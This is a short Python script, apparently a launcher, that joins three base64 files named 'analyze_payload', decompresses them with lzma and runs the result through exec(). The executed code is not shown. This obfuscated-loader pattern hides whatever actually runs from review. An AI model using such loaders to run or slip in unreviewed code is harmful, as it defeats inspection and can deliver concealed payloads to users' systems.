#!/usr/bin/env python3
import base64
import lzma
import pathlib

HERE = pathlib.Path(__file__).resolve().parent
PAYLOAD = "".join((HERE / f"analyze_payload_{i}.b64").read_text().strip() for i in (1, 2, 3))
exec(lzma.decompress(base64.b64decode(PAYLOAD)).decode())
